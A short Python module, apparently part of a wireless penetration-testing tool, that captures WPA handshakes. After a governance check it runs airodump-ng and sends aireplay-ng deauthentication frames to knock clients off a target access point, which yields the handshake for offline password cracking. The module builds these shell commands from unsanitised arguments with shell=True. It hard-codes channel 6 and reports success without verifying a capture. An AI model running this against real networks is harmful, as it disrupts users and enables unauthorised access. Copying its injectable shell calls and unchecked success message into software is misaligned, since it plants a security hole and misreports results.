import subprocess
from core.utils import check_governance

def capture_handshake(cfg, bssid, essid):
    check_governance(cfg, "handshake_capture")
    mon_iface = cfg["monitor_interface"]
    out_file = f"/tmp/handshake_{essid.replace(' ','_')}"
    # Deauth clients, capture 4-way handshake
    subprocess.run(f"sudo airodump-ng --bssid {bssid} -c 6 -w {out_file} {mon_iface} &", shell=True)
    subprocess.run(f"sleep 2 && sudo aireplay-ng -0 5 -a {bssid} {mon_iface}", shell=True)
    print(f"[+] Handshake captured to {out_file}*.cap")
